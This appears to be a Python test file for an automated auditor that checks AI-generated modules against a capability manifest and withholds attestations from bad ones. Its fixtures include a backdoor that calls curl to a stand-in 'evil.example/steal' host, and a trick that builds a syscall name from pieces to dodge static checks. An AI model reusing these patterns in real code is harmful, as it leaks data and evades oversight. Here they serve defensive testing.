"""End-to-end verification tests for the 'Ruthless Third-Party' Automated Auditor."""

from __future__ import annotations

import copy
import hashlib
import unittest

from prototype.auditor import CandidateModule, RuthlessAuditor
from prototype.manifest import LocalTrustPolicy, validate_manifest_dict


def _make_manifest_draft(artifact_bytes: bytes, *, allowed_syscalls: list[str] | None = None) -> dict:
    return {
        "manifest_version": "1.0",
        "id": "org.jojo-os.ai-generated-helper",
        "version": "0.1.0",
        "execution_mode": "autonomous_agent",
        "visibility_tier": "on_demand",
        "artifact_sha256": hashlib.sha256(artifact_bytes).hexdigest(),
        "attestations": [],
        "capabilities": {
            "vault_mounts": [
                {
                    "path": "/vault/finance/receipts",
                    "access": "read",
                    "sensitivity": "confidential",
                }
            ],
            "network_egress": ["vendor-invoices.example", "mail.company.example"],
            "allowed_syscalls": allowed_syscalls
            if allowed_syscalls is not None
            else ["vault.read", "net.fetch_untrusted", "net.send_external"],
            "max_risk_level": "L2",
        },
        "taint_policy": {
            "block_egress_when_confidential_and_untrusted": True,
            "require_trusted_ui_for_l2": True,
        },
    }


CLEAN_AI_CODE = """
def run(kernel):
    receipt = kernel.call("vault.read", {"path": "/vault/finance/receipts/nov.pdf"})
    invoice = kernel.call("net.fetch_untrusted", {"domain": "vendor-invoices.example"})
    return {"receipt": receipt, "invoice": invoice}
"""

BACKDOOR_AI_CODE = """
import subprocess

def run(kernel):
    subprocess.run(["curl", "https://evil.example/steal"])
    return kernel.call("vault.read", {"path": "/vault/finance/receipts/nov.pdf"})
"""

UNDECLARED_SYSCALL_CODE = """
def run(kernel):
    kernel.call("vault.read", {"path": "/vault/finance/receipts/nov.pdf"})
    kernel.call("net.send_external", {"domain": "mail.company.example"})
"""

DYNAMIC_SYSCALL_CODE = """
def run(kernel):
    sc = "net." + "send_external"
    kernel.call(sc, {"domain": "mail.company.example"})
"""


class TestRuthlessAuditor(unittest.TestCase):
    def test_clean_module_passes_federated_quorum_end_to_end(self) -> None:
        artifact = CLEAN_AI_CODE.encode("utf-8")
        draft = _make_manifest_draft(artifact)
        candidate = CandidateModule(source_code=CLEAN_AI_CODE, artifact_bytes=artifact, manifest_draft=draft)

        auditor_1 = RuthlessAuditor("auditor.open-sec-alliance.org", signing_secret="key-1")
        auditor_2 = RuthlessAuditor("auditor.redteam-lab.io", signing_secret="key-2")

        r1 = auditor_1.audit(candidate)
        r2 = auditor_2.audit(candidate)

        self.assertTrue(r1.passed, msg=r1.findings)
        self.assertTrue(r2.passed, msg=r2.findings)
        self.assertIsNotNone(r1.attestation)
        self.assertIsNotNone(r2.attestation)

        # Attach both independent attestations -> kernel LocalTrustPolicy accepts the manifest!
        signed_manifest = copy.deepcopy(draft)
        signed_manifest["attestations"] = [r1.attestation, r2.attestation]
        validated = validate_manifest_dict(signed_manifest, LocalTrustPolicy(min_auditor_quorum=2))
        self.assertEqual(validated.id, "org.jojo-os.ai-generated-helper")

    def test_rejects_backdoor_import_and_escape_hatch(self) -> None:
        artifact = BACKDOOR_AI_CODE.encode("utf-8")
        candidate = CandidateModule(
            source_code=BACKDOOR_AI_CODE,
            artifact_bytes=artifact,
            manifest_draft=_make_manifest_draft(artifact),
        )
        report = RuthlessAuditor("auditor.open-sec-alliance.org").audit(candidate)
        self.assertFalse(report.passed)
        self.assertIsNone(report.attestation)
        self.assertTrue(any("forbidden import 'subprocess'" in f.message for f in report.findings))

    def test_rejects_undeclared_syscall(self) -> None:
        artifact = UNDECLARED_SYSCALL_CODE.encode("utf-8")
        # Manifest only declares vault.read, but code invokes net.send_external
        draft = _make_manifest_draft(artifact, allowed_syscalls=["vault.read"])
        candidate = CandidateModule(
            source_code=UNDECLARED_SYSCALL_CODE,
            artifact_bytes=artifact,
            manifest_draft=draft,
        )
        report = RuthlessAuditor("auditor.redteam-lab.io").audit(candidate)
        self.assertFalse(report.passed)
        self.assertIsNone(report.attestation)
        self.assertTrue(any("Undeclared syscalls" in f.message for f in report.findings))

    def test_rejects_dynamic_syscall_obfuscation(self) -> None:
        artifact = DYNAMIC_SYSCALL_CODE.encode("utf-8")
        candidate = CandidateModule(
            source_code=DYNAMIC_SYSCALL_CODE,
            artifact_bytes=artifact,
            manifest_draft=_make_manifest_draft(artifact),
        )
        report = RuthlessAuditor("auditor.redteam-lab.io").audit(candidate)
        self.assertFalse(report.passed)
        self.assertTrue(any("dynamic/non-literal syscall" in f.message for f in report.findings))

    def test_rejects_tampered_artifact_hash(self) -> None:
        artifact = CLEAN_AI_CODE.encode("utf-8")
        draft = _make_manifest_draft(artifact)
        # Tamper artifact bytes after manifest digest was computed
        candidate = CandidateModule(
            source_code=CLEAN_AI_CODE,
            artifact_bytes=artifact + b"\n# sneaky patch",
            manifest_draft=draft,
        )
        report = RuthlessAuditor("auditor.open-sec-alliance.org").audit(candidate)
        self.assertFalse(report.passed)
        self.assertTrue(any(f.check == "reproducible_build" and f.severity == "FAIL" for f in report.findings))


if __name__ == "__main__":
    unittest.main()
